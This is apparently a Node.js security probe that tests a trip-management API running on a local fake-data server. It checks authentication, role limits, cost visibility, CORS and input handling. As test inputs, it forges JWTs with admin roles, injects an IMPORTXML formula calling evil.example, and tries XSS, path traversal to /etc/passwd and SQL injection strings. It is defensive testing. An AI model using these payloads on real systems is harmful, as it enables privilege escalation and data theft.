'use strict';
/**
 * Security probe (audit Phase 2, 30 Dec 2026). Runs ONLY against the local fake-data copy started by e2e/server.js
 * (http://localhost:3000, fake users, nothing leaves this machine). Usage: node e2e/security-probe.js routes.json
 * routes.json = ["GET /api/v1/...", ...] (every route of the app). Prints findings; exits 1 if any HIGH finding.
 */
const fs = require('fs');
const crypto = require('crypto');
const API = 'http://localhost:3000';
const PW = 'Test-pass-123';
const routes = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const findings = [];
const note = (sev, area, text) => { findings.push({ sev, area, text }); };

async function call(method, path, { token, body, headers = {}, cookie } = {}) {
  const h = { ...headers };
  if (token) h.Authorization = `Bearer ${token}`;
  if (cookie) { h.Cookie = cookie; h['X-Requested-With'] = 'OTMS'; }
  if (body !== undefined) h['Content-Type'] = 'application/json';
  const res = await fetch(API + path, { method, headers: h, body: body === undefined ? undefined : (typeof body === 'string' ? body : JSON.stringify(body)), redirect: 'manual' });
  const text = await res.text();
  let json = null; try { json = JSON.parse(text); } catch { /* not json */ }
  return { status: res.status, json, text, headers: res.headers };
}
async function login(u) {
  const r = await call('POST', '/api/v1/auth/login', { body: { username: u, password: PW } });
  if (!r.json || !r.json.data) throw new Error(`login ${u} failed: ${r.status} ${r.text.slice(0, 120)}`);
  return { token: r.json.data.accessToken, cookie: (r.headers.get('set-cookie') || '').split(';')[0], setCookie: r.headers.get('set-cookie') || '' };
}
const fill = (p) => p.replace(/:(\w+)/g, (m, k) => (/date/i.test(k) ? '2026-11-01' : /month/i.test(k) ? '2026-11' : `TEST-${k}-1`));
const PUBLIC = new Set(['GET /api/v1/health', 'POST /api/v1/auth/login', 'POST /api/v1/auth/google', 'GET /api/v1/auth/config', 'POST /api/v1/auth/refresh', 'POST /api/v1/auth/logout', 'POST /api/v1/auth/reset-code']);

// Cost words. A hit for a role that must not see costs is reported with the field name so it can be checked by hand.
const COST_KEY = /(amount|cost|price|salary|gross|toll|budget|saving|spend|rupee|inr|rate_per|ot_rate|^rate$|payable|paid|value_rs|_rs$|per_km_rs|money)/i;
function costKeys(obj, path = '', out = new Set()) {
  if (Array.isArray(obj)) { for (const x of obj.slice(0, 50)) costKeys(x, path, out); return out; }
  if (obj && typeof obj === 'object') for (const [k, v] of Object.entries(obj)) {
    if (COST_KEY.test(k) && v !== null && v !== '' && v !== 0 && typeof v !== 'object' && typeof v !== 'boolean') out.add(`${path}${k}`);
    costKeys(v, `${path}${k}.`, out);
  }
  if (typeof obj === 'string' && /₹\s?\d/.test(obj)) out.add(`${path}(₹ text)`);
  return out;
}

(async () => {
  const S = { op: await login('op'), l1: await login('l1'), l3: await login('l3'), ad: await login('ad'), sa: await login('sa') };

  // 1. Every non-public route refuses a caller with no sign-in.
  let open = 0;
  for (const r of routes) {
    if (PUBLIC.has(r) || r.includes('/digest')) continue;
    const [m, p] = r.split(' ');
    const res = await call(m, fill(p), { body: m === 'GET' ? undefined : {} });
    if (res.status !== 401) { open += 1; note('HIGH', 'Sign-in', `${r} answered ${res.status} without sign-in`); }
  }
  note('INFO', 'Sign-in', `${routes.length - PUBLIC.size} protected routes checked without sign-in; ${open} answered without 401.`);

  // 2. Data entry (OPERATOR) can never delete, and sees no costs anywhere.
  for (const r of routes.filter((x) => x.startsWith('DELETE '))) {
    const res = await call('DELETE', fill(r.slice(7)), { token: S.op.token });
    if (res.status !== 403) note(res.status < 300 ? 'HIGH' : 'MEDIUM', 'Roles', `Data entry: ${r} answered ${res.status} (expected 403)`);
  }
  const roleCost = {};
  for (const [who, label] of [['op', 'Data entry'], ['l1', 'Manager'], ['l3', 'Approver']]) {
    for (const r of routes.filter((x) => x.startsWith('GET ') && !PUBLIC.has(x))) {
      const p = fill(r.slice(4));
      const res = await call('GET', `${p}${p.includes('?') ? '&' : '?'}from=2026-09-01&to=2026-12-31&period=all`, { token: S[who].token });
      if (res.status !== 200 || !res.json) continue;
      const hits = [...costKeys(res.json.data)];
      if (hits.length) (roleCost[label] = roleCost[label] || []).push(`${r} → ${hits.slice(0, 4).join(', ')}`);
    }
  }
  for (const [label, list] of Object.entries(roleCost)) for (const x of list) note('REVIEW', 'Costs', `${label} sees: ${x}`);

  // 3. Admin-only actions refused for data entry.
  for (const [m, p, b] of [['POST', '/api/v1/users', { username: 'x.test', displayName: 'X', role: 'SUPER_ADMIN', password: 'Aa-123456789' }], ['GET', '/api/v1/audit'], ['GET', '/api/v1/storage/backups'], ['POST', '/api/v1/storage/backups/run', {}], ['GET', '/api/v1/users']]) {
    const res = await call(m, p, { token: S.op.token, body: b });
    if (res.status < 300) note('HIGH', 'Roles', `Data entry could ${m} ${p} (${res.status})`);
  }

  // 4. Forged and broken tokens.
  const [h64, p64] = S.op.token.split('.');
  const payload = JSON.parse(Buffer.from(p64, 'base64url').toString());
  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
  const forged = {
    'alg none': `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ ...payload, role: 'SUPER_ADMIN' })}.`,
    'role changed, old signature': `${h64}.${b64({ ...payload, role: 'SUPER_ADMIN' })}.${S.op.token.split('.')[2]}`,
    'signed with a guessed key': (() => { const hp = `${h64}.${b64({ ...payload, role: 'SUPER_ADMIN' })}`; return `${hp}.${crypto.createHmac('sha256', 'secret').update(hp).digest('base64url')}`; })(),
    expired: (() => { const hp = `${h64}.${b64({ ...payload, exp: 1000 })}`; return `${hp}.${S.op.token.split('.')[2]}`; })(),
    garbage: 'abc.def.ghi',
  };
  for (const [k, t] of Object.entries(forged)) {
    const res = await call('GET', '/api/v1/users', { token: t });
    if (res.status !== 401) note('HIGH', 'Tokens', `Forged token (${k}) answered ${res.status}`);
  }

  // 5. Refresh token: rotation and reuse.
  const fresh = await login('op');
  const r1 = await call('POST', '/api/v1/auth/refresh', { cookie: fresh.cookie, body: {} });
  const r2 = await call('POST', '/api/v1/auth/refresh', { cookie: fresh.cookie, body: {} }); // the old cookie again
  if (r1.status !== 200) note('MEDIUM', 'Sessions', `First refresh failed (${r1.status})`);
  const newCookie = (r1.headers.get('set-cookie') || '').split(';')[0];
  if (r2.status === 200) {
    const r3 = await call('POST', '/api/v1/auth/refresh', { cookie: newCookie, body: {} });
    note(r3.status === 200 ? 'MEDIUM' : 'INFO', 'Sessions', `Old refresh cookie reused right away: ${r2.status} (grace window); new one afterwards: ${r3.status}`);
  }
  const lo = await call('POST', '/api/v1/auth/logout', { cookie: newCookie, body: {} });
  const r4 = await call('POST', '/api/v1/auth/refresh', { cookie: newCookie, body: {} });
  if (r4.status === 200) note('HIGH', 'Sessions', `Refresh still works after sign-out (${lo.status})`);
  const sc = S.op.setCookie;
  note(/httponly/i.test(sc) ? 'INFO' : 'HIGH', 'Sessions', `Refresh cookie flags (test server, not production): ${sc.replace(/=[^;]+/, '=…')}`);

  // 6. Wrong passwords: lock-out, and no hint whether a user exists.
  const bad = [];
  for (let i = 0; i < 7; i += 1) bad.push((await call('POST', '/api/v1/auth/login', { body: { username: 'l2', password: `Wrong-${i}-pass` } })).status);
  const after = await call('POST', '/api/v1/auth/login', { body: { username: 'l2', password: PW } });
  note(after.status === 200 ? 'MEDIUM' : 'INFO', 'Sign-in', `7 wrong passwords: ${bad.join(',')}; right password after that: ${after.status} ${after.json && after.json.error ? after.json.error.message : ''}`);
  const nouser = await call('POST', '/api/v1/auth/login', { body: { username: 'no.such.user', password: 'Wrong-1-pass' } });
  const wrongpw = await call('POST', '/api/v1/auth/login', { body: { username: 'l1', password: 'Wrong-1-pass' } });
  if (JSON.stringify(nouser.json && nouser.json.error && nouser.json.error.message) !== JSON.stringify(wrongpw.json && wrongpw.json.error && wrongpw.json.error.message)) note('LOW', 'Sign-in', `Different messages for unknown user and wrong password: "${nouser.json?.error?.message}" vs "${wrongpw.json?.error?.message}"`);

  // 7. Hidden fields refused, then formula injection (data entry).
  const hid = await call('POST', '/api/v1/trips', { token: S.op.token, body: { Entered_By: 'USR-X', Version: 99, Is_Deleted: true, Created_By: 'USR-X', Trip_ID: 'TRP-HACK' } });
  const hf = hid.json?.error?.details?.fields || {};
  if (['Entered_By', 'Version', 'Is_Deleted', 'Created_By', 'Trip_ID'].every((k) => /not allowed/.test(hf[k] || ''))) note('INFO', 'Hidden fields', 'System fields (Entered_By, Version, Is_Deleted, Created_By, Trip_ID) are refused when sent');
  else note('HIGH', 'Hidden fields', `System fields not all refused: ${JSON.stringify(hf)}`);
  const masters = await call('GET', '/api/v1/vehicles', { token: S.ad.token });
  const veh = masters.json && masters.json.data && (masters.json.data.items || masters.json.data)[0];
  const trip = await call('POST', '/api/v1/trips', { token: S.op.token, body: {
    Trip_Date: '2026-12-20', Vehicle_ID: veh && veh.Vehicle_ID, Start_KM: 90000, Closing_KM: 90040, Trip_Type: 'Other', Driver_Name: 'TESTDRIVER ONE', Employees_Travelled: 10,
    Remarks: '=IMPORTXML("http://evil.example/x","//a")' } });
  if (trip.status < 300) {
    const t = trip.json.data;
    // The API hands back the text as typed; the sheet write adds an apostrophe (db/sanitize.js, unit-tested in core.test.js),
    // CSV exports add one too (core/export.js), and Excel exports write text cells only – so it never runs as a formula.
    note('INFO', 'Injection', `Formula-like text accepted as plain text: ${JSON.stringify(t.Remarks)} (sheet write and CSV export add an apostrophe)`);
    for (const k of ['Entered_By', 'Created_By', 'Trip_ID']) if (['USR-SOMEONE-ELSE', 'USR-FAKE', 'TRP-HACK'].includes(t[k])) note('HIGH', 'Hidden fields', `Data entry set ${k} to ${t[k]}`);
    if (String(t.Is_Deleted) === 'true' || t.Version === 99) note('MEDIUM', 'Hidden fields', 'Data entry set Is_Deleted / Version on create');
  } else note('LOW', 'Injection', `Test trip not created (${trip.status} ${JSON.stringify(trip.json?.error?.details || trip.json?.error?.message || '')}) – injection not checked on trips`);
  const xss = await call('POST', '/api/v1/vehicles', { token: S.sa.token, body: { Vehicle_No: 'TN 99 Z 0777', Vehicle_Type: 'Bus', Capacity: '40', Status: 'Active', Notes: '<img src=x onerror=alert(1)>' } });
  note('INFO', 'Injection', `Script text in a master field (${xss.status} ${JSON.stringify(xss.json?.error?.details || '')}); safe only if the screens never insert it as HTML – checked separately (no innerHTML).`);

  // 8. Escalation through own account.
  const me = await call('GET', '/api/v1/auth/me', { token: S.op.token });
  const myId = me.json && me.json.data && (me.json.data.user || me.json.data).id;
  for (const [m, p, b] of [['PATCH', `/api/v1/users/${myId}`, { role: 'SUPER_ADMIN' }], ['PUT', `/api/v1/users/${myId}`, { role: 'SUPER_ADMIN' }], ['POST', `/api/v1/users/${myId}/role`, { role: 'SUPER_ADMIN' }]]) {
    const res = await call(m, p, { token: S.op.token, body: b });
    if (res.status < 300) note('HIGH', 'Roles', `Data entry changed own role via ${m} ${p}`);
  }

  // 9. CORS: another website cannot read replies with the user's sign-in.
  const evil = await call('GET', '/api/v1/auth/me', { token: S.op.token, headers: { Origin: 'https://evil.example' } });
  const acao = evil.headers.get('access-control-allow-origin');
  if (acao === '*' || acao === 'https://evil.example') note('HIGH', 'CORS', `Allows origin ${acao}`);
  else note('INFO', 'CORS', `Unknown website: allow-origin = ${acao || '(none)'}`);
  const pre = await call('OPTIONS', '/api/v1/trips', { headers: { Origin: 'https://evil.example', 'Access-Control-Request-Method': 'DELETE' } });
  if (pre.headers.get('access-control-allow-origin') === 'https://evil.example') note('HIGH', 'CORS', 'Preflight allowed for an unknown website');

  // 10. Big and broken bodies, odd IDs.
  const big = await call('POST', '/api/v1/trips', { token: S.op.token, body: JSON.stringify({ Remarks: 'x'.repeat(300000) }) });
  note(big.status === 413 ? 'INFO' : 'LOW', 'Input', `300 KB body on a normal route: ${big.status}`);
  const broken = await call('POST', '/api/v1/trips', { token: S.op.token, body: '{"a":' });
  if (broken.status >= 500) note('MEDIUM', 'Input', `Broken JSON gives ${broken.status}`);
  for (const id of ["../../etc/passwd", "' OR 1=1 --", '%00', 'A'.repeat(5000), '.*']) {
    const res = await call('GET', `/api/v1/trips/${encodeURIComponent(id)}`, { token: S.op.token });
    if (res.status >= 500) note('MEDIUM', 'Input', `Odd ID ${JSON.stringify(id.slice(0, 20))} gives ${res.status}`);
  }
  // 11. Error replies never show internals.
  const e = await call('GET', '/api/v1/trips/%E0%A4%A', { token: S.op.token });
  if (/at \w+ \(|node_modules|\/src\//.test(e.text)) note('MEDIUM', 'Errors', 'An error reply shows code paths');
  // 12. Security headers on API replies.
  const hh = (await call('GET', '/api/v1/health')).headers;
  for (const k of ['x-content-type-options', 'x-frame-options', 'strict-transport-security', 'content-security-policy']) if (!hh.get(k)) note('LOW', 'Headers', `API reply has no ${k}`);

  const order = { HIGH: 0, MEDIUM: 1, LOW: 2, REVIEW: 3, INFO: 4 };
  findings.sort((a, b) => order[a.sev] - order[b.sev]);
  for (const f of findings) console.log(`${f.sev.padEnd(6)} ${f.area.padEnd(13)} ${f.text}`);
  console.log(`\nHIGH ${findings.filter((f) => f.sev === 'HIGH').length} · MEDIUM ${findings.filter((f) => f.sev === 'MEDIUM').length} · LOW ${findings.filter((f) => f.sev === 'LOW').length} · REVIEW ${findings.filter((f) => f.sev === 'REVIEW').length}`);
  process.exit(findings.some((f) => f.sev === 'HIGH') ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(2); });
